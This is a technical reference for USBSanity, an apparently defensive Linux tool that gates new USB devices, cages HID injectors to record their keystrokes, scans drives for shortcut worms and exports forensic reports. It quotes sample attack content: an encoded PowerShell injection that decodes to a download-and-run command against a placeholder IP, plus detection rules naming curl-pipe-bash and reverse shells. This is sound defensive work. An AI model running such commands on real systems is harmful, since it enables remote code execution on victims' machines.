# USBSanity: technical reference

Analyse USB devices **before** the Linux kernel is allowed to trust them.

When you plug a device in, USBSanity holds it at the kernel's authorization
gate, reads everything it claims about itself, decides whether it is what it
pretends to be, and — for anything that looks like a HID injection device —
runs its payload into a cage where the keystrokes are recorded and **nothing
reaches the system**. You then see the exact commands the device tried to run.

Targets BadUSB, Rubber Ducky / "ruky" style HID injectors, keyboard-in-a-flash-drive
composites, rogue USB ethernet adapters, and malicious storage.

## How the gate works

Linux exposes `authorized_default` on every USB root hub. Set it to `0` and the
kernel still fully enumerates a new device — it reads the descriptors, so we can
inspect it — but binds **no driver** to it. A keyboard cannot type. A flash drive
cannot mount. An ethernet adapter cannot route. The device sits inert until we
write `1` to its `authorized` attribute.

That single mechanism is what makes analysis-before-access possible rather than
a race against the attacker.

A consequence that shapes the design: while a device is deauthorized the kernel
does **not** create its interface nodes (`/sys/bus/usb/devices/1-1:1.0` simply
does not exist). So USBSanity cannot learn what interfaces a device has from
sysfs at the one moment it matters most. Instead it parses the raw descriptor
bytes out of `/sys/bus/usb/devices/1-1/descriptors`, which the kernel *does*
populate during enumeration, before the authorization check. See M2.

## Modules

| # | Module | Status |
|---|--------|--------|
| M0 | `core` — data model, config, logging, event bus | done |
| M1 | `interceptor` — udev monitor + kernel authorization gate | done |
| M2 | `profiler` — raw USB descriptor parser | done |
| M3 | `analyzer` — heuristic risk scoring | done |
| M4 | `sandbox.hid` — the keystroke cage (`EVIOCGRAB`) | done |
| M5 | `sandbox.decoder` — deobfuscation, IOCs, target inference | done |
| M6 | `sandbox.storage` — namespaced read-only mount + content scan | done |
| M7 | `policy` — allow / block / quarantine / prompt, device pinning | done |
| M8 | `ui` — PyQt6 dashboard (overview, device details, activity), tray, terminal mode | done |
| M9 | `forensics` — incident timeline and report export | done |
| — | `notify` — desktop alerts via the session notification daemon | done |

Modules never import each other. They communicate over the event bus in
`usbsanity/core/events.py`, which is what makes each one testable on its own:
you can feed the analyzer a synthetic `device.profiled` event with no USB
hardware present at all.

## Install

```sh
# Arch
sudo pacman -S python-pyudev python-evdev python-pyqt6
# Debian / Ubuntu
sudo apt install python3-pyudev python3-evdev python3-pyqt6
# Fedora
sudo dnf install python3-pyudev python3-evdev python3-pyqt6
# or anywhere, with pip (the [ui] extra pulls in PyQt6)
pip install '.[ui]'
```

PyQt6 is only needed for the on-screen window. The daemon never uses it, and
without it `usbsanity ui` shows the same alerts in the terminal.

## Usage

```sh
# What does the bus look like right now?
python3 -m usbsanity status
python3 -m usbsanity devices          # now includes every interface descriptor

# Risk-score everything currently plugged in. No root needed.
python3 -m usbsanity scan

# Show the descriptor detection against synthetic attack hardware.
python3 -m usbsanity simulate --list
python3 -m usbsanity simulate badusb

# Show the keystroke cage judging replayed payloads. No hardware needed.
python3 -m usbsanity replay --list
python3 -m usbsanity replay windows-ducky
python3 -m usbsanity replay slow-injector --notify

# See a payload keystroke by keystroke, with timings.
python3 -m usbsanity replay windows-ducky --timeline

# A payload whose real command is never typed in the clear.
python3 -m usbsanity replay obfuscated --timeline

# Cage one device by hand and watch it type, live.
sudo python3 -m usbsanity cage 4-2 --live

# What is on the drive? Scan a synthetic malicious one, no hardware needed.
python3 -m usbsanity scanfs --sample
python3 -m usbsanity scanfs --sample-worm   # a USB shortcut-virus infection
python3 -m usbsanity clean /run/media/$USER/LABEL   # remove it (asks first)
python3 -m usbsanity clean --sample                 # try it on a fake infection
python3 -m usbsanity scanfs ~/some/directory

# Mount a real connected drive read-only, in isolation, and read it.
sudo python3 -m usbsanity inspect 4-2

# Check that desktop alerts actually reach your notification daemon.
python3 -m usbsanity notify-test badusb

# Watch devices arrive, without touching anything. Start here.
python3 -m usbsanity watch
python3 -m usbsanity watch --no-notify   # log only, no popups

# Actually gate the bus. Needs root.
sudo python3 -m usbsanity watch --enforce

# Release or cut off one device by hand.
sudo python3 -m usbsanity allow 4-2
sudo python3 -m usbsanity block 4-2

# ...and make it stick (M7). A pin is by fingerprint, not port.
sudo python3 -m usbsanity allow 4-2 --remember
sudo python3 -m usbsanity block 4-2 --remember
sudo python3 -m usbsanity block --model 05ac:12a8   # every device of a model
python3 -m usbsanity rules                          # list; --remove ID to drop
python3 -m usbsanity pending                        # what the daemon is holding

# If the daemon died with the gate closed and nothing you plug in works:
sudo python3 -m usbsanity unlock

# What happened? (M9) Read back the audit trail the daemon wrote.
python3 -m usbsanity incidents                 # one line per plug-in
python3 -m usbsanity incidents --notable --since 7d
python3 -m usbsanity timeline --since 2h       # every event, in plain English
python3 -m usbsanity report 3 -o incident.md   # full report; .json for JSON
python3 -m usbsanity report --verify incident.md
python3 -m usbsanity incidents --sample        # try it on a generated log
```

## The keystroke cage (M4)

A Rubber Ducky's descriptors are indistinguishable from a cheap keyboard's,
because it *is* a keyboard — that is the attack. Nothing M2 or M3 can read
will separate them. The only difference is what the device does in the first
few seconds after it is plugged in, so the cage lets it act, into a dead end:

1. The device arrives unauthorized, so it cannot type — but it also has no
   input node, so we cannot watch it.
2. We authorize it. `usbhid` binds and `/dev/input/eventN` appears.
3. We open that node and `EVIOCGRAB` it. A grabbed evdev node delivers to
   exactly one reader. X11, Wayland and the VT console all stop seeing the
   device. It types as fast as it likes into a buffer that goes nowhere.
4. We watch live and stop the moment the stream condemns itself, rather than
   serving out the window.

**The honest caveat:** steps 2 and 3 are not atomic. Between the driver
binding and our grab there is a window — measured, logged and audited on
every capture, typically under two milliseconds — in which a keystroke would
reach the session. Injectors do not usually type into it, because they must
wait for the host to load the driver before their keystrokes go anywhere at
all, which is why Ducky Script opens with a 500–3000 ms `DELAY`. It is a real
window, not a theoretical one. Closing it properly needs per-interface
authorization, and that is M4's next refinement.

### Two independent detectors

**Rhythm** answers *how* it was typed. A Ducky's default inter-key delay is a
few milliseconds — an order of magnitude past a human — and its gaps are
near-identical, because a microcontroller has no fingers. USBSanity checks
both the rate and the *coefficient of variation* of the gaps. The second one
matters more: it catches an injector deliberately throttled to 85 wpm to slip
under any rate threshold, because a fixed firmware delay varies by 1% where a
person varies by 35% or more. This works on a payload nobody has ever seen.

**Content** answers *what* was typed. The transcript is matched against 15
behaviours — Run dialog, encoded PowerShell, `curl | bash`, reverse shells,
credential paths, defence tampering — each mapped to MITRE ATT&CK.

The two carry different authority, and keeping that straight is what stops
false positives:

| Rhythm | Content | Verdict |
|---|---|---|
| machine | anything | **block** — nothing with fingers types like this |
| human | hostile | **prompt** — may be the person at the keyboard; held for you |
| human | clean | **allow** |

A person typing `curl … | bash` is a real thing that happens. Blocking the
keyboard in their hands over the content alone is the false positive that
teaches someone to switch the tool off.

### Reading what the payload actually says (M5)

M4 can tell you a device typed `powershell -w hidden -enc aQBlAHgA…`, and
that encoding a command is suspicious. That is the question half-answered.
The operator's real question is *what did it say* — and the answer is right
there, encoded rather than encrypted, because the victim's own shell has to
decode it without a key.

So M5 decodes it and re-runs the intent rules over what comes out:

```
  what it was hiding
    base64/utf-16le →  iex(iwr http://192.0.2.1/a.ps1)

  indicators
      url        http://192.0.2.1/a.ps1
      ipv4       192.0.2.1

  written for Windows  ([GUI+r], powershell, -enc, iex)
```

"Downloaded code from the network" is only visible *after* decoding — the
typed text never showed it. Handles PowerShell `-EncodedCommand` (base64 of
UTF-16LE, which is what makes it the common case), plain base64, hex escapes
and `[char]`/`chr()` arithmetic, and it recurses, because nesting one blob
inside another is a standard evasion.

Two things keep it from inventing results: every decode is checked for
plausibility before it is believed — any long alphanumeric run is valid
base64 of *something*, and a serial number is not a hidden payload — and
both depth and output size are capped, since the input is attacker-supplied
and the decoders recurse.

The indicators and the inferred target OS go into the audit log as
structured values, which is what M9 builds its incident reports from.

### Recording a payload from a device that was already blocked

A BadUSB pendrive -- a flash drive that also declares a keyboard -- scores
100 on its descriptors alone. It is blocked outright and never reaches the
cage, so you learn what the device *is* but not what it was going to *do*.

Setting `sandbox.cage_blocked_hid` cages it anyway, purely to record the
payload:

```
  what it typed  (117 keystrokes)
    + 0.000s  [GUI+r]  ← opens the Windows Run dialog
    + 0.005s  powershell -w hidden -nop -enc aQBlAHgAKABpAHcAcgAgAGgAdAB0…
    + 0.580s  [ENTER]  ← executes the line
```

The verdict is settled before the cage opens and nothing the device does can
reopen it -- including saying nothing at all, so an injector cannot earn a
pass by waiting out the window. It is off by default because it does
authorize a known-bad device for a few hundred milliseconds.

### Safety

Scoped tightly, because a bug here costs the user their keyboard:

- Only devices the analyzer marks **inspect** *and* which declare a keyboard
  are caged. Pre-existing devices are never touched.
- The grab is released in a `finally`, on every path including an exception.
- If the cage raises, the device is deauthorized — we do not know what it
  did, so it does not get to stay.
- The idle timeout ends the capture within `hid_idle_timeout` for a keyboard
  that simply is one, so a real keyboard is unusable for ~3s, not 12.
- In observe-only mode the cage will not grab a device the session has
  already bound, since that would pull a working keyboard out from under the
  user. Use `usbsanity cage <devpath>` to test one named device instead.

## The storage sandbox (M6)

The other half of what a dropped USB stick is for. M4 asks what a device
does when it can type; this asks what it carries.

It is **not an antivirus** and does not pretend to be one — there is no
signature database and it would lose to one. What it looks for is *deception*,
which is a statement of fact rather than a heuristic about badness:

| What it finds | Why it is not an accident |
|---|---|
| `holiday.jpg` whose first bytes are `MZ` | the file is lying about its type |
| `invoice.pdf.exe` | Windows hides known extensions by default |
| `Resume‮fdp.exe` | a right-to-left override renders it as `Resume.pdf` |
| `autorun.inf` naming a target | the signature of a drive built to infect |
| a `.desktop` launcher with `Exec=` | the Linux disguised shortcut |
| one executable on an otherwise empty drive | the shape of a drop, not of use |

Script contents go through **M5's intent rules**, so a `curl … | bash` inside
a `.ps1` on the drive is judged by exactly the same patterns as one typed by a
HID injector — including the deobfuscation, so a base64 blob in a file is
decoded before it is judged. The attack is the same attack; only the delivery
differs.

**A drive is read before it is trusted, not because it looked wrong.** A
malicious drive's descriptors are indistinguishable from an ordinary one's —
the same problem the keystroke cage exists for, one layer up — so a clean risk
score is not grounds to skip reading it.

### Drives your desktop mounts (`scan_mounted`)

`inspect_storage` (our own read-only mount in a sandbox) is off by default,
because mounting runs kernel filesystem code over attacker-chosen bytes. But in
observe-only mode, or for a drive let through without it, your desktop mounts
the drive anyway. So USBSanity watches for that mount for as long as the
drive stays plugged in (`mounted_wait_seconds = 0`; KDE, for one, mounts a
drive only when you open it) and reads the files **through it** the moment it
appears. That adds no kernel
exposure, since the driver has already run. It is how a shortcut virus on an
ordinary-looking flash drive gets noticed and shown in the app. **Clean virus**
then works through the same mount, in observe-only mode too. Turn it off with
`scan_mounted = false`.

To check a drive without opening it, press **Scan drive** on its page in the
window (or `usbsanity ui --scan 4-2`). The daemon then reads it right away: through
the desktop's mount if there is one, otherwise with its own read-only, sandboxed
mount. That second case is the `inspect_storage` scan, run because you asked
for it.

### The USB shortcut virus

The commonest real-world USB infection gets its own detector
(`sandbox/shortcuts.py`). The worm moves your files into a hidden folder,
puts a `.lnk` with the same name and a folder icon in the drive's root, and
makes that shortcut run a script from a stash of generated names
(`u953724.vbs`). The script opens the real folder so the click seems to
work, and meanwhile installs the payload on the PC: in the case this was
built from, it added Defender exclusions and copied a DLL kept as
`u641590.dat` into System32, then ran it with `rundll32`.

Each step is reported as a fact, with no signature database:

| Finding | What it means |
|---|---|
| `fs.shortcut_virus_lnk` | a shortcut named after a folder beside it (or the volume label, or with a folder icon) that runs `wscript`/`cmd`/`rundll32`/... |
| `fs.lnk_padded_arguments`, `fs.lnk_hidden_window` | the command is pushed out of the Properties box with whitespace; it runs minimised |
| `fs.worm_stash` | several `u123456.ext`-style names in one directory, scripts among them |
| `fs.disguised_executable` | a Windows PE named `.dat`, `.bin`, or with no extension (drivers and `.efi` excepted) |
| `fs.payload_install` | a script that finds itself on the drive and copies into System32 / runs `rundll32` / `regsvr32 /s` |
| `fs.decoy_folder` | a script that also opens a drive folder in Explorer as cover |
| `fs.hidden_system_folder` | a root folder with hidden+system set (read via the vfat ioctl; exFAT and NTFS don't expose it on Linux) |

When these line up, the drive gets one headline, **`fs.shortcut_worm`**. It
names the launcher, the stash and the payload, says which folder your files
were moved into, and gives the clean-up steps. It still fires after an
antivirus has deleted the `.lnk` but left the stash, which is the usual
state of a "cleaned" stick.

`.lnk` files are parsed per [MS-SHLLINK] (LinkInfo, StringData, shell
items, environment-variable blocks). Every offset is bounds-checked, and the
tests feed it truncated and mutated shortcuts. What a shortcut runs then goes
through the same intent rules as a typed payload.

### Cleaning it: the "Clean virus" button

A drive the scan finds infected gets a **Clean virus** button on its alert
card in the USBSanity window. The same thing is available from the terminal:
`usbsanity ui --clean 9-2` asks the daemon, and `usbsanity clean <mountpoint>`
cleans a drive you have mounted yourself (no root needed).

What it removes is exactly what the scan pinned down: the launcher
shortcuts, the generated-name files in the stash, payloads disguised as data,
and autorun.inf. **Your files are never touched.** Nothing is deleted
outright. Each file is copied into a quarantine folder
(`/var/lib/usbsanity/quarantine/` for the daemon,
`~/.local/share/usbsanity/quarantine/` for `clean`), hashed and verified,
and listed in a `manifest.json`. Only then is the original removed. The
copies are read-only and end in `.quarantine`. On FAT32 the hidden/system
flags are cleared too, which is what `attrib -h -s -r /s /d` does. On exFAT
and NTFS Linux cannot see those flags, so the result tells you to run
`attrib` once on Windows (safe once the virus is gone).

The daemon is careful about the button:

- It only cleans a drive whose **last scan found a shortcut worm**. The
  button cannot be used to get an arbitrary device mounted read-write.
- It refuses in observe-only mode, accepts the command only from root or the
  socket's owner (like allow/block), and runs one clean per drive at a time.
- The drive is mounted read-write **inside a throwaway mount namespace**
  with `nosuid,nodev,noexec`, the same containment as the read-only scan.
  Symlinks and paths that leave the drive are refused.
- Afterwards it rescans with the normal read-only scan, and the policy engine
  decides on what is actually there now. A clean drive is let through and
  its card disappears; anything else stays blocked.
- `storage.clean_requested` and `storage.cleaned` go into the audit trail,
  so cleanings show up in `usbsanity timeline` and incident reports.

### The caveat, and it is bigger than M4's

Mounting a filesystem runs kernel filesystem code over bytes an attacker
chose. That is a real, well-exercised attack surface: the ext4, NTFS and FAT
drivers have all had memory-corruption bugs reachable from a crafted image.
USBSanity cannot make that go away, and a tool claiming otherwise would be
lying to you.

What it does is bound it:

- **read-only**, plus `nosuid,nodev,noexec,noatime` — nothing on the drive can
  run, become setuid, or become a device node, and reading it does not alter
  the evidence;
- **inside a throwaway mount namespace**, so the mount never appears in your
  session. A mount made in the daemon's own namespace would be visible to the
  file manager and the desktop indexer, and exposing an untrusted drive to the
  session is not sandboxing it. When the scanning process exits the namespace
  dies and the mount goes with it — that is the containment, not a tidy-up;
- **a short allow-list of filesystems**. `vfat`, `exfat`, `ntfs`, `ext*`,
  `iso9660`, `udf`, `hfsplus`. A `squashfs` or `btrfs` stick is refused rather
  than mounted, and refusing it is itself reported. Every driver not invoked
  is attack surface never touched;
- **bounded work** — file count, depth, bytes read and wall-clock are all
  capped, because it is the attacker who decides how many files there are;
- **symlinks are never followed**, so a link to `/` cannot walk the scanner
  out of the mount point and into the host.

The residual risk is the kernel driver itself. The only way to avoid it
completely is not to mount, which is why `inspect_storage` is **off by
default**.

## Remembered decisions (M7)

The analyzer and the sandboxes only *propose* a verdict. The policy engine
weighs that against your saved rules and publishes one decision per step;
the daemon just carries it out. Rules live in `/var/lib/usbsanity/policy.json`,
and a running daemon picks up changes within a second, so
`allow --remember` on a held device releases it with no restart.

A rule pins a device by its **fingerprint**: ids, serial, firmware revision
and the full interface layout -- never the port. So a pinned flash drive that
comes back also declaring a keyboard is a stranger again, which is the BadUSB
case. The order rules apply in is the security argument:

1. a block rule wins over everything;
2. an analyzer BLOCK wins over a pin -- a pin is only as strong as a serial
   number, and a serial is trivial to copy;
3. a pin resolves the rest, except that a pinned device that can type still
   goes through the cage (`policy.pin_skips_cage` turns that off);
4. otherwise the analyzer's proposal, routed to a sandbox or held for you.

Model-wide rules can only block. "Every device with this vendor:product id is
fine" is not something anyone can know about hardware an attacker can buy.

Held devices are listed by `usbsanity pending`. Rule-made decisions do not
pop up a notification: you already made them.

## The on-screen window (M8)

`usbsanity ui` opens a desktop app with three pages, styled with
**Catppuccin**:

- **Dashboard**: live tiles (connected devices, waiting for you, blocked
  now, threats stopped this session), the devices that need you with their
  **Allow / Block** or **Clean virus** buttons, and a live activity feed.
- **Devices**: every device on the bus, including those already plugged in
  when the daemon started, in a sortable, filterable table. Select one to see
  everything USBSanity knows about it, in tabs:
  - **Overview**: vendor, product, IDs, serial, port, USB version, speed,
    power, firmware, kernel authorization, first and last seen, fingerprint.
  - **Interfaces**: every interface descriptor the device declares.
  - **Security**: the risk score, the decision, and every finding from
    every stage, with severity, points and ATT&CK ids. Click one to see why it
    was raised.
  - **Sandbox**: what the keystroke cage recorded (the payload as typed, what
    was hidden inside it, which shortcuts it hit and what they do on your
    machine) or what the drive scan found (suspicious files, indicators, the
    shortcut virus).
  - **History**: that device's own timeline.
- **Activity**: the full event log, filterable by severity and text.

A tray icon in the colour of the worst alert keeps it running when the window
is closed, and you get a notification when a device needs you while the window
is hidden. It replaced the earlier Quickshell panel, so it runs on any distro
(X11 or Wayland).

```sh
usbsanity ui                 # the window (run as yourself, not sudo)
usbsanity ui --demo          # sample alerts, no daemon, no root: try it now
usbsanity ui --theme latte   # mocha (default) | macchiato | frappe | latte
usbsanity ui --oled          # pure black backgrounds (dark flavours)
usbsanity ui --follow        # the same stream in the terminal
usbsanity ui --allow 4-2     # one-shot commands, e.g. from a keybinding
usbsanity ui --clean 7-3
```

**Themes.** The theme picker at the bottom of the sidebar switches live
between the four Catppuccin flavours: Mocha (the default), Macchiato and
Frappé are dark, Latte is light. **OLED black** next to it makes the dark
flavours' backgrounds pure `#000000`, which suits OLED screens. Your choice is
remembered in `~/.config/usbsanity/ui.conf`. Every colour in the window comes
from the active palette (`ui/themes.py`, official Catppuccin values), so
status colours stay consistent in every flavour.

To start it with your session, copy `packaging/usbsanity-ui.desktop` to
`~/.config/autostart/`.

The window talks to the root daemon over its Unix socket (`socket_path`,
default `/run/usbsanity/usbsanity.sock`), in newline-delimited JSON. On
connect the daemon sends a snapshot containing its live device inventory,
how it is running, and the recent backlog. Every event after that carries a
timestamp. The window reconnects by itself when the daemon restarts. Commands are honoured only from root
and the socket's owner, checked by `SO_PEERCRED`. Everything on a card is
chosen by whoever built the device, so labels are forced to plain text and
tooltips are escaped: a device named `<img src=...>` shows exactly that,
literally. What the window shows is decided in plain Python (`ui/state.py`,
`ui/registry.py`) and tested without a display; the widgets are tested
headless.

## Desktop alerts

Anything the analyzer does not clear is announced on the desktop through the
session's notification daemon (mako, dunst, anything implementing the
freedesktop spec). A blocked device is sent at `critical` urgency and stays on
screen until dismissed; a held one expires on its own.

The daemon runs as root, so it cannot simply call `notify-send` — root has no
notification daemon of its own and the alert would vanish. `usbsanity/notify`
finds the logged-in user's session bus at `/run/user/<uid>/bus` and sends as
that user. Under systemd the daemon starts before anyone has logged in, so the
lookup is repeated rather than cached at startup. `notify-test` exists because
that whole path is invisible until the one moment an alert mattered.

Three brakes keep it from becoming noise, all tunable under `[notify]` in
`config.toml`:

- **relevance** — a clean, allowed device is never announced;
- **repetition** — the same device saying the same thing is announced once per
  `cooldown_seconds` (default 5 min), and a re-announcement *replaces* the
  existing bubble rather than stacking under it. A device whose verdict has
  *changed* skips the cooldown, because that is real news;
- **volume** — `max_per_minute` (default 5) is a hard ceiling; everything over
  it collapses into a single "N alerts suppressed" summary.

## Forensics (M9)

Every module writes structured records to `/var/log/usbsanity/events.jsonl`
through `core.log.audit` -- detection, descriptors, score and findings (with
titles and ATT&CK ids), the policy decision, what the cage recorded, the
storage scan, every authorize/block, and manual `allow`/`block` with the sudo
user. Full keystroke captures go to `captures/` beside it, and the log records
which capture belongs to which device.

M9 reads that back. It is read-only and pure, so it works the same on a log
copied off the attacked machine:

- **`incidents`** groups records into one incident per plug-in (a replugged
  device is a new incident) and shows the worst verdict, the score, where the
  device ended up (*authorized*, *blocked*, *held*, or *observed* when the
  daemon was not enforcing) and the ATT&CK techniques.
- **`timeline`** prints every event in plain English; `--incident N` for one.
- **`report`** exports one incident as Markdown (for people, and for a project
  report) or JSON (for tools): the summary, what the device declared, every
  finding by stage, the decision, the payload exactly as typed and decoded,
  the storage scan, the timeline, and an evidence section.

The evidence section embeds the raw records and a SHA-256 over them (each
record as sorted-key compact JSON), plus hashes of the log and the capture.
`report --verify FILE` checks both ways: the report's records still match its
own hash (it was not edited), and the log still contains an incident with
that hash (the log was not edited, and the report really came from it). Device
strings are attacker-chosen, so they are neutralised in Markdown tables and
payloads are fenced so that backticks inside them cannot close the block.

The audit trail needs a writable `/var/log/usbsanity`, i.e. root. `watch`
says so when it cannot record.

## How a device is judged

M3 scores a device out of 100 by summing the weight of every finding, then
proposes a verdict: **block** at 70+, **inspect** at 35+, **prompt** at 15+,
otherwise **allow**. A device that declares a keyboard is never auto-allowed
however clean it looks, because descriptors only say what a device *may* do --
M4's keystroke cage is what shows what it actually does.

Structural findings (what the interfaces say the device can do) carry the heavy
weights, because firmware cannot hide them and still work. Identity findings
(vendor IDs, product names, serials) are trivially spoofable, so they only ever
nudge the score.

## Safety

Two failure modes would make this tool worse than useless. Both are guarded:

- **The machine's own hardware.** Devices on ports the platform marks as built
  in (sysfs `removable` = `fixed`: a laptop's keyboard, webcam and radios) are
  always allowed (`trust_internal`). A built-in keyboard that re-enumerates
  after suspend therefore never arrives as a stranger to be held. A plugged-in
  device cannot fake this, because the attribute describes the port, not the
  device.

- **Locking you out.** If your only keyboard is USB and USBSanity deauthorizes
  it, the machine is unusable. Every device already plugged in when the daemon
  starts is recorded as trusted and can never be blocked, and root hubs are
  never touched.
- **A dead bus after a crash.** `engage()` records each hub's previous
  `authorized_default` so shutdown can restore it; the systemd unit runs
  `usbsanity unlock` on stop; and the command exists for manual recovery.

`enforce` defaults to **false**. USBSanity will not gate your bus until you
explicitly ask it to.
